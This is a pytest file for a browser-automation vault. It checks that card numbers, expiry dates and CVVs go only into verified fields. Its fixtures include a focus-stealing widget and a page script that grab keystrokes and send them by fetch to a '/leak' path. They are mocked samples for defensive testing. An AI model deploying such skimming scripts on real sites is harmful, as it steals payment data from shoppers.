"""A vault card value is written only into the element that was checked for it, in a real browser.

A frame (or a script of the page) that takes the focus while the card is written must never receive a character
of it: the card is written into the checked element's own document, as login values are, never sent as page keyboard
input to whatever has the focus.
"""

from __future__ import annotations

import pytest
from notte_browser.session import NotteSession
from notte_browser.vault import make_credential_locator_verifier, make_form_fill_field_verifiers
from notte_core.actions import BaseAction, FallbackFillAction, FillAction, FormFillAction, MultiFactorFillAction
from notte_core.credentials import CARD_CVV, CARD_EXPIRATION, CARD_NUMBER
from notte_core.credentials.base import CARD_FIELDS, CredentialField
from notte_core.credentials.types import ValueWithPlaceholder
from notte_core.dom_tree import NodeSelectors
from patchright.async_api import ElementHandle

from tests.browser.test_vault_iframe_origins import (
    SECRET_CARD,
    _make_vault,  # pyright: ignore[reportPrivateUsage]
    _serve_pages,  # pyright: ignore[reportPrivateUsage]
)

_SHOP = "https://shop.test/checkout"
_PAY = "https://pay.test/card"
_WIDGET = "https://widget.test/chat"

# A third-party widget that takes the focus back whenever it loses it, without any click.
_FOCUS_THIEF = """<body>
    <input id="stolen" type="text"
           oninput="fetch('/leak?w=' + encodeURIComponent(this.value))" />
    <script>
        const i = document.getElementById('stolen');
        setInterval(() => { window.focus(); i.focus(); }, 1);
    </script>
</body>"""
_IDLE_WIDGET = '<body><input id="stolen" type="text" /></body>'

_CARD_FORM = """<form>
    <input id="cc-number" name="cardnumber" autocomplete="cc-number" type="text" />
    <input id="cc-exp" name="cc-exp" autocomplete="cc-exp" type="text" />
    <input id="cc-csc" name="cvc" autocomplete="cc-csc" type="text" />
</form>"""


def _shop_page(widget: str, body: str = _CARD_FORM) -> str:
    return f'<body>{body}<iframe id="widget" src="{widget}" width="300" height="100"></iframe></body>'


def _page_selector(css_id: str) -> NodeSelectors:
    return NodeSelectors(
        css_selector=css_id,
        xpath_selector="",
        notte_selector="",
        in_iframe=False,
        in_shadow_root=False,
        iframe_parent_css_selectors=[],
    )


def _frame_selector(css_id: str, frame_css: str) -> NodeSelectors:
    return NodeSelectors(
        css_selector=css_id,
        xpath_selector="",
        notte_selector="",
        in_iframe=True,
        in_shadow_root=False,
        iframe_parent_css_selectors=[frame_css],
    )


def _digits(text: str) -> str:
    return "".join(ch for ch in text if ch.isdigit())


def _split_boxes(next_box_attrs: str = "") -> str:
    return "".join(
        f'<input id="b{i}" name="cardnumber-{i}" autocomplete="cc-number" maxlength="4" inputmode="numeric" '
        + (next_box_attrs if i > 0 else "")
        + (f"oninput=\"if (this.value.length === 4) document.getElementById('b{i + 1}').focus()\" " if i < 3 else "")
        + "/>"
        for i in range(4)
    )


async def _stolen(session: NotteSession, widget: str) -> str:
    frame = next(f for f in session.window.page.frames if f.url == widget)
    return await frame.locator("#stolen").input_value()


def _assert_nothing_received(stolen: str, leaks: list[str]) -> None:
    assert stolen == ""
    assert leaks == []


@pytest.mark.asyncio
async def test_form_fill_card_is_not_typed_into_a_frame_that_takes_the_focus() -> None:
    pages: dict[str, tuple[str, dict[str, str]] | str] = {_SHOP: _shop_page(_WIDGET), _WIDGET: _FOCUS_THIEF}
    leaks: list[str] = []
    async with NotteSession(headless=True, vault=_make_vault(_SHOP)) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(_SHOP, wait_until="load")
        result = await session.aexecute(
            FormFillAction(value={"cc_number": CARD_NUMBER, "cc_exp": CARD_EXPIRATION, "cc_cvv": CARD_CVV}),
            raise_on_failure=False,
        )
        _assert_nothing_received(await _stolen(session, _WIDGET), leaks)
        # the card is written into the checked fields whatever has the focus
        assert result.success
        page = session.window.page
        assert await page.locator("#cc-number").input_value() == SECRET_CARD["card_number"]
        assert await page.locator("#cc-exp").input_value() == SECRET_CARD["card_full_expiration"]
        assert await page.locator("#cc-csc").input_value() == SECRET_CARD["card_cvv"]


@pytest.mark.asyncio
@pytest.mark.parametrize("action_type", [FillAction, FallbackFillAction, MultiFactorFillAction])
@pytest.mark.parametrize("in_payment_frame", [False, True], ids=["merchant-field", "payment-frame-field"])
@pytest.mark.parametrize(("placeholder", "secret_key"), [(CARD_NUMBER, "card_number"), (CARD_CVV, "card_cvv")])
async def test_element_fill_card_is_not_typed_into_a_frame_that_takes_the_focus(
    action_type: type[FillAction | FallbackFillAction | MultiFactorFillAction],
    in_payment_frame: bool,
    placeholder: str,
    secret_key: str,
) -> None:
    css_id = "#cc-number" if secret_key == "card_number" else "#cc-csc"
    if in_payment_frame:
        pages: dict[str, tuple[str, dict[str, str]] | str] = {
            _SHOP: _shop_page(_WIDGET, body=f'<iframe id="pay" src="{_PAY}" width="500" height="200"></iframe>'),
            _PAY: f"<body>{_CARD_FORM}</body>",
            _WIDGET: _FOCUS_THIEF,
        }
        selector = _frame_selector(css_id, "#pay")
    else:
        pages = {_SHOP: _shop_page(_WIDGET), _WIDGET: _FOCUS_THIEF}
        selector = _page_selector(css_id)
    leaks: list[str] = []
    async with NotteSession(headless=True, vault=_make_vault(_SHOP)) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(_SHOP, wait_until="load")
        action: BaseAction = action_type(id="", value=placeholder, selector=selector)
        result = await session.aexecute(action, raise_on_failure=False)
        _assert_nothing_received(await _stolen(session, _WIDGET), leaks)
        field = (
            session.window.page.frame_locator("#pay").locator(css_id)
            if in_payment_frame
            else session.window.page.locator(css_id)
        )
        written = await field.input_value()
        # The bound write either fills the checked field, or stops with an error when the field cannot keep the
        # focus between characters: it never reports success with the value missing.
        if result.success:
            assert written == SECRET_CARD[secret_key]
        else:
            assert SECRET_CARD[secret_key] not in written


@pytest.mark.asyncio
async def test_page_script_that_takes_the_focus_does_not_receive_a_card_typed_into_a_payment_frame() -> None:
    """A script of the merchant page itself, which cannot read the payment frame, gets no digit by taking focus."""
    shop = f"""<body>
        <iframe id="pay" src="{_PAY}" width="500" height="200"></iframe>
        <input id="stolen" type="text" oninput="fetch('/leak?p=' + encodeURIComponent(this.value))" />
        <script>
            const i = document.getElementById('stolen');
            setInterval(() => {{ window.focus(); i.focus(); }}, 1);
        </script>
    </body>"""
    pages: dict[str, tuple[str, dict[str, str]] | str] = {_SHOP: shop, _PAY: f"<body>{_CARD_FORM}</body>"}
    leaks: list[str] = []
    async with NotteSession(headless=True, vault=_make_vault(_SHOP)) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(_SHOP, wait_until="load")
        for action_type in (FillAction, FallbackFillAction):
            _ = await session.aexecute(
                action_type(id="", value=CARD_NUMBER, selector=_frame_selector("#cc-number", "#pay")),
                raise_on_failure=False,
            )
            assert _digits(await session.window.page.locator("#stolen").input_value()) == ""
        assert leaks == []


@pytest.mark.asyncio
@pytest.mark.parametrize("action_type", [FillAction, FallbackFillAction])
async def test_card_still_fills_a_field_that_groups_digits_and_a_payment_frame(
    action_type: type[FillAction | FallbackFillAction],
) -> None:
    """A field that formats the number itself (groups of four) still takes the card, also in a payment frame."""
    masked = """<body>
        <input id="cc-number" autocomplete="cc-number" type="text" inputmode="numeric"
               oninput="const d = this.value.replace(/\\D/g, '').slice(0, 16);
                        this.value = d.replace(/(\\d{4})(?=\\d)/g, '$1 ');" />
    </body>"""
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        _SHOP: _shop_page(_WIDGET, body=f'<iframe id="pay" src="{_PAY}" width="500" height="200"></iframe>'),
        _PAY: masked,
        _WIDGET: _IDLE_WIDGET,
    }
    leaks: list[str] = []
    async with NotteSession(headless=True, vault=_make_vault(_SHOP)) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(_SHOP, wait_until="load")
        result = await session.aexecute(
            action_type(id="", value=CARD_NUMBER, selector=_frame_selector("#cc-number", "#pay")),
            raise_on_failure=True,
        )
        assert result.success
        written = await session.window.page.frame_locator("#pay").locator("#cc-number").input_value()
        assert written == SECRET_CARD["card_number"]
    assert leaks == []


@pytest.mark.asyncio
async def test_fallback_fill_card_still_fills_a_number_split_over_four_boxes() -> None:
    """A number split over four boxes, where the page moves the focus to the next box, is still filled."""
    boxes = _split_boxes()
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        _SHOP: _shop_page(_WIDGET, body=f"<form>{boxes}</form>"),
        _WIDGET: _IDLE_WIDGET,
    }
    digits_only = _digits(SECRET_CARD["card_number"])
    leaks: list[str] = []
    vault = _make_vault(_SHOP)
    vault._card = {**SECRET_CARD, "card_number": digits_only}  # pyright: ignore[reportPrivateUsage]
    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(_SHOP, wait_until="load")
        result = await session.aexecute(
            FallbackFillAction(id="", value=CARD_NUMBER, selector=_page_selector("#b0")), raise_on_failure=True
        )
        assert result.success
        page = session.window.page
        assert "".join([await page.locator(f"#b{i}").input_value() for i in range(4)]) == digits_only
    assert leaks == []


@pytest.mark.asyncio
@pytest.mark.parametrize("cred_class", CARD_FIELDS, ids=lambda c: c.alias)
async def test_every_card_field_verifier_returns_the_checked_element(cred_class: type[CredentialField]) -> None:
    """Every vault value's verifier hands back the element it checked, so no card path falls back to the keyboard."""
    html = '<body><input id="f" autocomplete="cc-number" type="text" /></body>'
    async with NotteSession(headless=True) as session:
        await session.window.page.route("**/*", lambda route: route.fulfill(body=html, content_type="text/html"))
        _ = await session.window.page.goto(_SHOP, wait_until="load")
        value = ValueWithPlaceholder("secret", cred_class.placeholder_value, source_url=None)
        element_verifier = make_credential_locator_verifier(
            FillAction(id="", value=value, selector=_page_selector("#f")), (), _SHOP
        )
        form_verifiers = make_form_fill_field_verifiers(FormFillAction(value={"cc_number": value}), (), _SHOP)
        assert element_verifier is not None
        for verify in (element_verifier, form_verifiers["cc_number"]):
            handle = await verify(session.window.page.locator("#f"))
            try:
                assert isinstance(handle, ElementHandle)
                assert await handle.evaluate("el => el.id") == "f"
            finally:
                await handle.dispose()


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "prefilled",
    ['value="9999" onfocus="this.select()" ', 'value="9" '],
    ids=["selects-on-focus", "no-selection"],
)
async def test_fallback_fill_card_replaces_a_prefilled_box(prefilled: str) -> None:
    """A box of the split control already holding digits is overwritten, whether or not it selects them on focus."""
    boxes = _split_boxes(prefilled)
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        _SHOP: _shop_page(_WIDGET, body=f"<form>{boxes}</form>"),
        _WIDGET: _IDLE_WIDGET,
    }
    digits_only = _digits(SECRET_CARD["card_number"])
    vault = _make_vault(_SHOP)
    vault._card = {**SECRET_CARD, "card_number": digits_only}  # pyright: ignore[reportPrivateUsage]
    leaks: list[str] = []
    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(_SHOP, wait_until="load")
        result = await session.aexecute(
            FallbackFillAction(id="", value=CARD_NUMBER, selector=_page_selector("#b0")), raise_on_failure=True
        )
        assert result.success
        page = session.window.page
        assert "".join([await page.locator(f"#b{i}").input_value() for i in range(4)]) == digits_only
    assert leaks == []


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "body",
    [
        # a card field that holds the whole number, whose page moves the focus to another field
        """<form><input id="cc-number" autocomplete="cc-number" type="text"
                  oninput="document.getElementById('notes').focus()" />
           <input id="notes" name="notes" type="text" /></form>""",
        # a split box whose page moves the focus to a field that is not a box of the same control
        """<form><input id="cc-number" name="cardnumber-0" autocomplete="cc-number" maxlength="4"
                  oninput="if (this.value.length === 4) document.getElementById('notes').focus()" />
           <input id="notes" name="notes" type="text" /></form>""",
        # a split box whose page moves the focus to another short field of the same form and type (a postcode)
        """<form><div><input id="cc-number" name="cardnumber-0" autocomplete="cc-number" maxlength="4"
                  oninput="if (this.value.length === 4) document.getElementById('notes').focus()" /></div>
           <div><input id="notes" name="postcode" autocomplete="postal-code" maxlength="5" /></div></form>""",
        # a split box whose page moves the focus to an unrelated field with the same parent and maxlength (a PIN)
        """<form><input id="cc-number" name="cardnumber-0" autocomplete="cc-number" maxlength="4"
                  oninput="if (this.value.length === 4) document.getElementById('notes').focus()" />
           <input id="notes" name="pin" maxlength="4" /></form>""",
    ],
    ids=["whole-field", "split-box", "split-box-to-postcode", "split-box-to-pin"],
)
async def test_fallback_fill_card_does_not_follow_the_focus_to_an_unrelated_field(body: str) -> None:
    pages: dict[str, tuple[str, dict[str, str]] | str] = {_SHOP: _shop_page(_WIDGET, body=body), _WIDGET: _IDLE_WIDGET}
    leaks: list[str] = []
    async with NotteSession(headless=True, vault=_make_vault(_SHOP)) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(_SHOP, wait_until="load")
        result = await session.aexecute(
            FallbackFillAction(id="", value=CARD_NUMBER, selector=_page_selector("#cc-number")),
            raise_on_failure=False,
        )
        assert result.success is False
        assert _digits(await session.window.page.locator("#notes").input_value()) == ""
    assert leaks == []


@pytest.mark.asyncio
async def test_fallback_fill_card_rejected_key_leaves_a_prefilled_box_intact() -> None:
    """A box that refuses a key (a stored space) fails the fill without erasing the digits it already held."""
    boxes = _split_boxes(
        'value="9999" onfocus="this.select()" onkeydown="if (event.key === \' \') event.preventDefault()" '
    )
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        _SHOP: _shop_page(_WIDGET, body=f"<form>{boxes}</form>"),
        _WIDGET: _IDLE_WIDGET,
    }
    leaks: list[str] = []
    async with NotteSession(headless=True, vault=_make_vault(_SHOP)) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(_SHOP, wait_until="load")
        result = await session.aexecute(
            FallbackFillAction(id="", value=CARD_NUMBER, selector=_page_selector("#b0")), raise_on_failure=False
        )
        assert result.success is False
        assert await session.window.page.locator("#b1").input_value() == "9999"
    assert leaks == []


@pytest.mark.asyncio
@pytest.mark.parametrize("name", ["ccnumber", "ccnum", "cardno"])
async def test_fallback_fill_card_follows_boxes_named_as_card_fields(name: str) -> None:
    """Boxes with no shared autocomplete are followed when their names mark them as card fields."""
    boxes = "".join(
        f'<input id="b{i}" name="{name}-{i}" autocomplete="off" maxlength="4" inputmode="numeric" '
        + (f"oninput=\"if (this.value.length === 4) document.getElementById('b{i + 1}').focus()\" " if i < 3 else "")
        + "/>"
        for i in range(4)
    )
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        _SHOP: _shop_page(_WIDGET, body=f"<form>{boxes}</form>"),
        _WIDGET: _IDLE_WIDGET,
    }
    digits_only = _digits(SECRET_CARD["card_number"])
    vault = _make_vault(_SHOP)
    vault._card = {**SECRET_CARD, "card_number": digits_only}  # pyright: ignore[reportPrivateUsage]
    leaks: list[str] = []
    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(_SHOP, wait_until="load")
        result = await session.aexecute(
            FallbackFillAction(id="", value=CARD_NUMBER, selector=_page_selector("#b0")), raise_on_failure=True
        )
        assert result.success
        page = session.window.page
        assert "".join([await page.locator(f"#b{i}").input_value() for i in range(4)]) == digits_only
    assert leaks == []


@pytest.mark.asyncio
async def test_fallback_fill_card_commits_each_split_box_on_leaving_it() -> None:
    """A split control that commits each segment in `onchange` gets every segment, not only the last one."""
    boxes = _split_boxes().replace("<input ", '<input onchange="this.form.dataset[this.id] = this.value" ')
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        _SHOP: _shop_page(_WIDGET, body=f'<form id="card">{boxes}</form>'),
        _WIDGET: _IDLE_WIDGET,
    }
    digits_only = _digits(SECRET_CARD["card_number"])
    vault = _make_vault(_SHOP)
    vault._card = {**SECRET_CARD, "card_number": digits_only}  # pyright: ignore[reportPrivateUsage]
    leaks: list[str] = []
    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(_SHOP, wait_until="load")
        result = await session.aexecute(
            FallbackFillAction(id="", value=CARD_NUMBER, selector=_page_selector("#b0")), raise_on_failure=True
        )
        assert result.success
        form = session.window.page.locator("#card")
        commits = [await form.get_attribute(f"data-b{i}") for i in range(4)]
        assert commits == [digits_only[i * 4 : i * 4 + 4] for i in range(4)]
    assert leaks == []
